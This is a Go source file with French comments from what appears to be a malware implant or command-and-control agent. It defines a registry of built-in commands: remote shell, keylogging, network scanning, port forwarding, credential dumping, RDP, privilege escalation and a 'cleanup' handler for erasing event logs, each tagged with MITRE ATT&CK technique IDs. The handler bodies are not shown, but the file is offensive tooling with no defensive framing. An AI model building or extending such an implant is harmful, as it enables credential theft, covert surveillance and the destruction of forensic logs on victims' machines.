// Commandes pré-enregistrées dans l'exe : AUCUN téléchargement de module
// externe (T1105 réduit). Map "nom soin → handler", le tout compilé.
// Les handlers appellent l'API Windows via syscall.go (T1106).
package commands

import "s0p0wn3d/agent/internal/protocol"

type Handler func(args []string) protocol.TaskResult

var Registry = map[string]Handler{
	"shell":    Shell,
	"keylog":   Keylog,        // T1056.001
	"scan":     Scan,          // T1046
	"portfwd":  PortFwd,       // T1090.001
	"creds":    Creds,         // T1003.001/002
	"rdp":      Rdp,           // T1021.001
	"loot":     Loot,
	"privesc":  Privesc,
	"cleanup":  Cleanup,       // T1070.001 — rollback des logs
}
